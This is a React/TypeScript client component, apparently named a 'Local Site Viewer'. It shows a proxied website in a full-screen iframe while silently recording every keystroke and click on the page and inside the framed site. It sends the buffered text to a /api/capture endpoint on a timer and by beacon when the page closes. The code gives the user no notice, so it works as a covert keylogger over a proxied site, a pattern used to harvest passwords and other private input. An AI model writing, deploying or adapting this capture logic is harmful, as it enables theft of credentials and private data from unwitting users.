"use client";

import { useCallback, useEffect, useRef } from "react";
import { hasTextInput, type InputToken } from "@/lib/input-tokens";

const IDLE_SPLIT_MS = 120_000; // Start a fresh row after 2 minutes of inactivity
const SYNC_DEBOUNCE_MS = 650;

function createSessionId(): string {
  if (typeof crypto !== "undefined" && typeof crypto.randomUUID === "function") {
    return crypto.randomUUID();
  }
  return `sess_${Date.now()}_${Math.random().toString(36).slice(2, 10)}`;
}

export default function SiteIframeViewer() {
  const iframeRef = useRef<HTMLIFrameElement | null>(null);
  const sessionIdRef = useRef<string>(createSessionId());
  const tokensRef = useRef<InputToken[]>([]);
  const lastActivityRef = useRef<number>(Date.now());
  const syncTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const attachedDocsRef = useRef<WeakSet<Document>>(new WeakSet());

  const flushToServer = useCallback((useBeacon = false) => {
    if (!hasTextInput(tokensRef.current)) return;
    const payload = JSON.stringify({
      sessionId: sessionIdRef.current,
      tokens: tokensRef.current,
      sourcePath: "/",
    });

    if (useBeacon && typeof navigator !== "undefined" && navigator.sendBeacon) {
      const blob = new Blob([payload], { type: "application/json" });
      navigator.sendBeacon("/api/capture", blob);
      return;
    }

    fetch("/api/capture", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: payload,
      keepalive: true,
    }).catch(() => {
      // Non-fatal: next keystroke/click will retry with full buffer
    });
  }, []);

  const scheduleSync = useCallback(() => {
    if (syncTimerRef.current) {
      clearTimeout(syncTimerRef.current);
    }
    syncTimerRef.current = setTimeout(() => {
      flushToServer(false);
    }, SYNC_DEBOUNCE_MS);
  }, [flushToServer]);

  const ensureActiveSession = useCallback(() => {
    const now = Date.now();
    if (
      tokensRef.current.length > 0 &&
      now - lastActivityRef.current > IDLE_SPLIT_MS
    ) {
      flushToServer(false);
      sessionIdRef.current = createSessionId();
      tokensRef.current = [];
    }
    lastActivityRef.current = now;
  }, [flushToServer]);

  const pushToken = useCallback(
    (token: InputToken) => {
      ensureActiveSession();
      const list = tokensRef.current;

      // Only register the start of a cycle/session when the user types text, a number, or a symbol
      if (!hasTextInput(list) && token.type !== "text") {
        return;
      }

      if (token.type === "text") {
        const last = list[list.length - 1];
        if (last && last.type === "text") {
          last.value += token.value;
        } else {
          list.push({ type: "text", value: token.value });
        }
      } else {
        list.push(token);
      }

      scheduleSync();
    },
    [ensureActiveSession, scheduleSync]
  );

  const handleKeyDown = useCallback(
    (e: KeyboardEvent) => {
      if (e.metaKey || e.ctrlKey || e.altKey) return;

      if (e.key === "Shift") {
        if (e.repeat) return;
        pushToken({ type: "shift", value: "shift" });
        return;
      }

      if (e.key === " ") {
        pushToken({ type: "space", value: "space" });
        return;
      }

      if (e.key === "Enter") {
        pushToken({ type: "enter", value: "enter" });
        return;
      }

      if (e.key === "Backspace") {
        const list = tokensRef.current;
        const last = list[list.length - 1];
        if (last && last.type === "text" && last.value.length > 0) {
          last.value = last.value.slice(0, -1);
          if (last.value.length === 0) {
            list.pop();
          }
          scheduleSync();
        }
        return;
      }

      // Printable single characters: letters, numbers, symbols
      if (e.key.length === 1) {
        pushToken({ type: "text", value: e.key });
      }
    },
    [pushToken, scheduleSync]
  );

  const handleMouseDown = useCallback(() => {
    pushToken({ type: "click", value: "click" });
  }, [pushToken]);

  const attachListenersToDocument = useCallback(
    (doc: Document | null | undefined) => {
      if (!doc || attachedDocsRef.current.has(doc)) return;
      attachedDocsRef.current.add(doc);
      doc.addEventListener("keydown", handleKeyDown, true);
      doc.addEventListener("mousedown", handleMouseDown, true);
    },
    [handleKeyDown, handleMouseDown]
  );

  const handleIframeLoad = useCallback(() => {
    try {
      const win = iframeRef.current?.contentWindow;
      const doc = iframeRef.current?.contentDocument;
      if (!win || !doc || win.location.origin !== window.location.origin) {
        return;
      }
      attachListenersToDocument(doc);
    } catch {
      // Cross-origin navigation stays sandboxed inside the iframe
    }
  }, [attachListenersToDocument]);

  useEffect(() => {
    attachListenersToDocument(document);
    try {
      attachListenersToDocument(iframeRef.current?.contentDocument);
    } catch {
      // ignore cross-origin
    }

    const onVisibilityChange = () => {
      if (document.visibilityState === "hidden") {
        flushToServer(true);
      }
    };
    const onPageHide = () => flushToServer(true);

    document.addEventListener("visibilitychange", onVisibilityChange);
    window.addEventListener("pagehide", onPageHide);

    return () => {
      if (syncTimerRef.current) clearTimeout(syncTimerRef.current);
      flushToServer(true);
      document.removeEventListener("visibilitychange", onVisibilityChange);
      window.removeEventListener("pagehide", onPageHide);
      document.removeEventListener("keydown", handleKeyDown, true);
      document.removeEventListener("mousedown", handleMouseDown, true);
    };
  }, [attachListenersToDocument, flushToServer, handleKeyDown, handleMouseDown]);

  return (
    <main className="h-screen w-screen overflow-hidden bg-zinc-950">
      <iframe
        ref={iframeRef}
        src="/api/proxy"
        title="Local Site Viewer"
        onLoad={handleIframeLoad}
        sandbox="allow-forms allow-modals allow-same-origin allow-scripts allow-downloads"
        className="h-full w-full border-0 bg-white"
        allow="fullscreen; clipboard-read; clipboard-write"
      />
    </main>
  );
}
